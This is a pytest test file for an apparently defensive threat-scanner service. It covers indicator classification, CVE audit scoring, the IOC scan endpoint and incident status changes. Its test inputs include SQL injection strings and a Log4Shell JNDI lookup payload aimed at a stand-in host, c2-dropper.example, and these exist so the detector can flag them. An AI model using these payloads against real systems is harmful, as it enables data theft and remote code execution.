import os
import sys
from unittest.mock import MagicMock, patch

os.environ["SKIP_AUTO_INIT"] = "1"
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

import pytest
from analyzer import classify_indicator, evaluate_asset_audit, inspect_indicator
from app import create_app


@pytest.fixture()
def client(tmp_path):
    db_file = tmp_path / "test_scanner.db"
    app = create_app(
        {
            "DATABASE_URL": f"sqlite:///{db_file}",
            "INTEL_SERVICE_URL": "http://intel-mock:5001",
            "SEED_DATA": True,
        }
    )
    app.config["TESTING"] = True
    with app.test_client() as test_client:
        yield test_client


def test_indicator_classification_and_detection():
    assert classify_indicator("198.51.100.66") == "IPV4"
    assert classify_indicator("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f") == "SHA256"
    assert classify_indicator("44d88612fea8a8f36de82e1278abb02f") == "MD5"
    assert classify_indicator("c2-dropper.example") == "DOMAIN"
    assert classify_indicator("' OR '1'='1' UNION SELECT * FROM users--") == "PAYLOAD"

    c2_result = inspect_indicator("198.51.100.66")
    assert c2_result["verdict"] == "CRITICAL"
    assert c2_result["risk_score"] >= 80
    assert len(c2_result["evidence_digest"]) == 64

    sqli_result = inspect_indicator("admin' OR '1'='1' UNION SELECT password FROM accounts")
    assert sqli_result["verdict"] in {"ELEVATED", "CRITICAL"}
    assert any(r["rule_id"] == "SQLI-001" for r in sqli_result["matched_rules"])

    clean_result = inspect_indicator("portal.warden.internal")
    assert clean_result["verdict"] == "CLEAR"
    assert clean_result["findings_count"] == 0


def test_asset_audit_scoring():
    sample_cves = [
        {
            "cve_id": "CVE-2025-31042",
            "affected_component": "openssh",
            "severity": "CRITICAL",
            "status": "OPEN",
        },
        {
            "cve_id": "CVE-2025-19204",
            "affected_component": "nginx",
            "severity": "HIGH",
            "status": "OPEN",
        },
        {
            "cve_id": "CVE-2024-45337",
            "affected_component": "openssh",
            "severity": "HIGH",
            "status": "PATCHED",
        },
    ]
    res = evaluate_asset_audit("edge-gw-01", "openssh, nginx", "EXTERNAL", sample_cves)
    assert res["findings_count"] == 2
    assert res["verdict"] in {"HIGH", "CRITICAL"}
    assert res["risk_score"] >= 60


def test_health_ready_metrics(client):
    assert client.get("/health").status_code == 200
    assert client.get("/ready").status_code == 200
    m = client.get("/metrics")
    assert m.status_code == 200
    assert b"warden_http_requests_total" in m.data
    assert b"warden_active_incidents_total" in m.data


def test_ioc_endpoint_and_auto_escalation(client):
    resp = client.post(
        "/api/scans/ioc",
        json={
            "indicator": "${jndi:ldap://c2-dropper.example/exploit}",
            "auto_escalate": True,
        },
    )
    assert resp.status_code == 201
    body = resp.get_json()
    assert body["verdict"] in {"ELEVATED", "CRITICAL"}
    assert body["escalated_incident"] is not None
    assert body["escalated_incident"]["status"] == "TRIAGE"

    scans = client.get("/api/scans").get_json()
    assert len(scans) >= 1


@patch("app.requests.get")
def test_asset_audit_endpoint_with_intel_service(mock_get, client):
    mock_response = MagicMock()
    mock_response.raise_for_status.return_value = None
    mock_response.json.return_value = [
        {
            "cve_id": "CVE-2025-24813",
            "title": "Apache Tomcat Partial PUT RCE",
            "affected_component": "tomcat",
            "severity": "CRITICAL",
            "cvss_score": 9.4,
            "status": "OPEN",
        }
    ]
    mock_get.return_value = mock_response

    resp = client.post(
        "/api/scans/audit",
        json={
            "target_host": "app-core-02.warden.internal",
            "software_stack": "tomcat, redis",
            "exposure": "EXTERNAL",
        },
    )
    assert resp.status_code == 201
    data = resp.get_json()
    assert data["findings_count"] == 1
    assert data["matched_cves"][0]["cve_id"] == "CVE-2025-24813"


def test_incident_lifecycle(client):
    create_resp = client.post(
        "/api/incidents",
        json={
            "title": "Suspicious Outbound DNS Tunneling",
            "severity": "HIGH",
            "source_target": "db-vault-03.warden.internal",
            "analyst_notes": "Anomalous TXT query volume observed.",
        },
    )
    assert create_resp.status_code == 201
    inc = create_resp.get_json()
    assert inc["status"] == "TRIAGE"

    patch_resp = client.patch(f"/api/incidents/{inc['id']}", json={"status": "CONTAINED"})
    assert patch_resp.status_code == 200
    assert patch_resp.get_json()["status"] == "CONTAINED"

    resolve_resp = client.patch(f"/api/incidents/{inc['id']}", json={"status": "RESOLVED"})
    assert resolve_resp.status_code == 200
    assert resolve_resp.get_json()["status"] == "RESOLVED"
